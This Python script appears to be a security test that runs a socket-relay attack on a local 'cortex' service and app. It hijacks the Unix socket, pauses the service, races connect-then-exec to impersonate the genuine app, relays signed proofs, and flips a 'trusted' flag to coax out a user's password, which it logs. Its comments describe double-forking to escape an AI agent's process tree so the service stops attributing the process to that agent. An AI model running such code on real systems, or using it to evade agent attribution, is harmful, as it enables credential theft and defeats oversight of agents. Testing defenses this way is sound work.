#!/usr/bin/env python3
"""The socket relay of critic 7A round 2, finding 1, against the real ad-hoc bundle (D-113).

A program of the same user moves the service's socket aside and listens on its path. It holds a
connection to the real service whose image is the genuine app (the connect-then-exec race of
`exec_race.py`), so the real service gives it nonces marked "trusted". It relays them to the real
app and forwards whatever the app sends back — a signed proof included — to the real service, to
get the window's token.

Two phases, one after the other, while the real app is running against the path:
  A  a plain fake: this Python process listens. The app must send it nothing (it checks who is at
     the other end before it says anything).
  B  fakes whose listener the kernel names as the genuine `cortex` of the bundle: a child takes
     the listener last and then execs the bundle's own `cortex` (a service of an invented record of
     its own); this process accepts later and relays. That passes the app's code check by a trick
     of timing — so the app signs, but it signs the process it saw. The real service must refuse
     every such proof.
The window's token must never be handed out.

D-117: phase B's fakes relay the app's nonce request — with the app's fresh key — to the real
service, and turn the answer into "not trusted" to make the app ask for the password. The real
service's proof of its key names the real service's process and this program's raced connection,
not what the app saw: the app must send nothing after the nonce. Every byte the app sends on a
fake is kept in <scratch-dir>/seen.bin, so the caller can look for the password in it.
   python3 -I scripts/socket_relay.py <socket> <service-pid> <app-program> <cortex-program>
       <scratch-dir> <out.json> [NAME=value ...]
Writes <scratch-dir>/ready when the fake is in place (the caller then starts the app), runs for
the seconds in RELAY_SECONDS (default 35), puts the real socket back and writes <out.json>.
RELAY_PHASES=B leaves phase A out; RELAY_ROUND is the longest time one phase-B fake stays on the
path (default 12 s); the file named by RELAY_STOP ends the relay early when it appears.
"""
import json
import os
import selectors
import signal
import socket
import sys
import time

sock_path, service, app_prog, cortex_prog, scratch, out = sys.argv[1:7]
service = int(service)
env = dict(a.split("=", 1) for a in sys.argv[7:])
seconds = float(env.pop("RELAY_SECONDS", "35"))
phases = env.pop("RELAY_PHASES", "AB")
round_s = float(env.pop("RELAY_ROUND", "12"))
stop_file = env.pop("RELAY_STOP", "")
run_dir = os.path.dirname(sock_path)
real_path = os.path.join(run_dir, "real.sock")
os.makedirs(scratch, exist_ok=True)


def read_http(s, timeout=5.0):
    """One HTTP/1.1 message from a blocking socket: (head lines, body)."""
    s.settimeout(timeout)
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = s.recv(65536)
        if not chunk:
            return None, b""
        buf += chunk
    head, body = buf.split(b"\r\n\r\n", 1)
    lines = head.decode("latin-1").split("\r\n")
    length = 0
    chunked = False
    for line in lines[1:]:
        k = line.lower()
        if k.startswith("content-length:"):
            length = int(line.split(":", 1)[1])
        if k.startswith("transfer-encoding:") and "chunked" in k:
            chunked = True
    if chunked:
        while not body.endswith(b"0\r\n\r\n"):
            chunk = s.recv(65536)
            if not chunk:
                break
            body += chunk
        out, rest = b"", body
        while rest:
            size, _, rest = rest.partition(b"\r\n")
            n = int(size.split(b";")[0] or b"0", 16)
            if n == 0:
                break
            out += rest[:n]
            rest = rest[n + 2:]
        return lines, out
    while len(body) < length:
        chunk = s.recv(65536)
        if not chunk:
            break
        body += chunk
    return lines, body[:length]


def ask_real(r, method, target, headers=None, body=b""):
    """A request on the raced connection to the real service: (status, body bytes)."""
    head = f"{method} {target} HTTP/1.1\r\nHost: cortexd\r\nConnection: keep-alive\r\nContent-Length: {len(body)}\r\n"
    for k, v in (headers or {}).items():
        head += f"{k}: {v}\r\n"
    r.sendall(head.encode() + b"\r\n" + body)
    lines, b = read_http(r, 15.0)
    if not lines:
        return 0, b""
    return int(lines[0].split()[1]), b


def answer(c, status, body):
    reason = {200: "OK", 401: "Unauthorized", 403: "Forbidden", 503: "Service Unavailable"}.get(status, "X")
    c.sendall(
        f"HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n".encode()
        + body
    )


# leave the caller's process tree (parent launchd, own session): the service would rightly take
# anything below an AI agent's shell for that agent
if os.fork() != 0:
    os._exit(0)
os.setsid()
if os.fork() != 0:
    os._exit(0)
pids = []

# 1 the real socket moves aside; the real service keeps listening on it
os.rename(sock_path, real_path)

# the raced app gets a record folder of its own whose socket accepts connections (this process
# holds the listener and never answers): it finds "a service running" and starts none
elsewhere = os.path.join(scratch, "elsewhere")
os.makedirs(os.path.join(elsewhere, "run"), mode=0o700, exist_ok=True)
quiet = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
quiet.bind(os.path.join(elsewhere, "run", "cortexd.sock"))
quiet.listen(128)

# 2 the raced connection: connect while the service is held, exec the genuine app in the parent
os.kill(service, signal.SIGSTOP)
r = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
r.connect(real_path)
if os.fork() != 0:
    # this process becomes the genuine app's image on that connection (its own record elsewhere,
    # no window): the real service reads that image's audit token at the first request
    app_env = dict(env)
    app_env["CORTEX_HOME"] = elsewhere
    app_env["CORTEX_APP_TEST"] = "nowindow"
    with open(os.path.join(scratch, "raced.pid"), "w") as f:
        f.write(str(os.getpid()))
    os.execve(app_prog, [app_prog], app_env)
time.sleep(1.0)
os.kill(service, signal.SIGCONT)
time.sleep(1.5)
st, b = ask_real(r, "POST", "/api/app/nonce")
first = json.loads(b or b"null") if st == 200 else None
seen = open(os.path.join(scratch, "seen.bin"), "ab")


def stopped():
    return bool(stop_file) and os.path.exists(stop_file)


res = {
    "raced_nonce": [st, (first or {}).get("trusted")],
    "sealed_requests": 0,
    "offers_relayed": 0,
    "phase_a": {"connections": 0, "bytes": 0},
    "phase_b": {"listeners": [], "connections": 0, "silent": 0, "requests": []},
    "nonces_relayed": 0,
    "proofs": [],
    "token_handed_out": False,
}


def fake_listener(path, genuine, n):
    """A listener at `path`; with `genuine`, a child takes it last and execs the bundle's cortex."""
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    l = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    l.bind(path)
    os.chmod(path, 0o600)
    l.setblocking(False)
    l.listen(16)
    if not genuine:
        return l, None
    rd, wr = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rd)
        l.listen(16)  # the last process to touch the listener: the kernel names it for new peers
        home = os.path.join(scratch, f"fake{n}")
        os.makedirs(home, exist_ok=True)
        e = dict(env)
        e.update(
            CORTEX_HOME=home,
            CORTEX_API_PORT=str(7801 + 12 * n),
            CORTEX_SERVICE_LABEL=f"app.cortex.daemon.relay{n}",
        )
        devnull = os.open("/dev/null", os.O_RDWR)
        for fd in (0, 1, 2):
            os.dup2(devnull, fd)
        os.write(wr, b"x")
        os.execve(cortex_prog, [cortex_prog, "daemon"], e)
    os.close(wr)
    os.read(rd, 1)
    os.close(rd)
    pids.append(pid)
    time.sleep(1.0)  # the exec has happened
    return l, pid


def handle(c, phase):
    """One request the app sent on a fake: relayed to the real service on the raced connection."""
    lines, body = read_http(c, 5.0)
    if not lines:
        phase["silent"] = phase.get("silent", 0) + 1
        c.close()
        return False
    method, target = lines[0].split()[0], lines[0].split()[1]
    seen.write(("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + body + b"\n")
    seen.flush()
    headers = {}
    for line in lines[1:]:
        k, _, v = line.partition(":")
        headers[k.strip().lower()] = v.strip()
    proof = headers.get("x-cortex-app-proof")
    sealed = headers.get("x-cortex-seal")
    if sealed:
        res["sealed_requests"] += 1
    phase["requests"].append(
        f"{method} {target}" + (" (with a proof)" if proof else "") + (" (sealed)" if sealed else "")
    )
    if target == "/api/app/nonce":
        # the app's fresh key goes to the real service; its signed offer comes back, and the answer
        # says "not trusted" so that the app would ask the person for the password
        st, b = ask_real(r, "POST", "/api/app/nonce", {"Content-Type": "application/json"}, body)
        res["nonces_relayed"] += 1
        try:
            v = json.loads(b or b"null")
            if isinstance(v, dict):
                if "offer" in v:
                    res["offers_relayed"] += 1
                v["trusted"] = False
                b = json.dumps(v).encode()
        except ValueError:
            pass
        answer(c, st, b)
    elif proof:
        fwd = {"x-cortex-app-proof": proof, "Content-Type": "application/json"}
        st, b = ask_real(r, method, target, fwd, body)
        res["proofs"].append({"request": f"{method} {target}", "real_service": st})
        if target.startswith("/api/app/token") and st == 200:
            res["token_handed_out"] = True
        answer(c, st, b)
    elif target.startswith("/api/events"):
        answer(c, 503, b"{}")
    else:
        st, b = ask_real(r, method, target, {"Content-Type": "application/json"}, body)
        answer(c, st, b)
    c.close()
    return bool(proof)


def accept_all(l):
    # never select or kqueue on the listener: registering it makes this process its last user,
    # and the kernel names the last user of a listener as the peer of a new connection
    got = []
    while True:
        try:
            c, _ = l.accept()
            c.setblocking(True)
            got.append(c)
        except BlockingIOError:
            break
    return got


# phase A: a plain fake on the path
a_path = os.path.join(run_dir, "fa.sock")
la, _ = fake_listener(a_path, False, 0)
os.rename(a_path, sock_path)
# phase B's listeners, made now (each with its genuine `cortex` image as the last owner)
blist = []
for n in range(3):
    p = os.path.join(run_dir, f"fb{n}.sock")
    l, pid = fake_listener(p, True, n)
    blist.append((p, l, pid))
    res["phase_b"]["listeners"].append(pid)
with open(os.path.join(scratch, "fakes.pids"), "w") as f:
    f.write("\n".join(str(p) for p in pids))
with open(os.path.join(scratch, "ready"), "w") as f:
    f.write("ready")

start = time.time()
a_until = start + min(10.0, seconds / 3) if "A" in phases else start
# A: accept everything for a while; the app must not say a word
while time.time() < a_until and not stopped():
    la.settimeout(0.5)
    try:
        c, _ = la.accept()
    except (socket.timeout, TimeoutError):
        continue
    res["phase_a"]["connections"] += 1
    c.settimeout(1.0)
    try:
        data = c.recv(65536)
    except (socket.timeout, TimeoutError):
        data = b""
    res["phase_a"]["bytes"] += len(data)
    c.close()
la.close()

# B: one genuine-image listener after another on the path. The listener is only ever accepted on
# (an accept does not change who the kernel names for the next connection); accepted connections
# are watched, the listener never is.
for p, l, pid in blist:
    if time.time() > start + seconds or stopped():
        break
    os.rename(p, sock_path)
    sel = selectors.DefaultSelector()
    round_end = min(start + seconds, time.time() + round_s)
    proved = False
    while time.time() < round_end and not proved and not stopped():
        for c in accept_all(l):
            res["phase_b"]["connections"] += 1
            sel.register(c, selectors.EVENT_READ)
        for key, _ in sel.select(timeout=0.05):
            sel.unregister(key.fileobj)
            proved = handle(key.fileobj, res["phase_b"]) or proved
    for key in list(sel.get_map().values()):
        key.fileobj.close()
    l.close()

# the token, tried once more with every proof the app gave (each was for one request only)
retry = []
for pr in res["proofs"]:
    st, _ = ask_real(r, "GET", "/api/app/token")
    retry.append(st)
res["token_without_proof_on_raced_connection"] = retry[0] if retry else ask_real(r, "GET", "/api/app/token")[0]
if res["token_without_proof_on_raced_connection"] == 200:
    res["token_handed_out"] = True

# put the real socket back
try:
    os.unlink(sock_path)
except FileNotFoundError:
    pass
os.rename(real_path, sock_path)
for n in range(3):
    try:
        os.unlink(os.path.join(run_dir, f"fb{n}.sock"))
    except FileNotFoundError:
        pass
for pid in pids:
    try:
        os.kill(pid, signal.SIGTERM)
    except ProcessLookupError:
        pass
seen.close()
with open(out, "w") as f:
    json.dump(res, f)
os._exit(0)
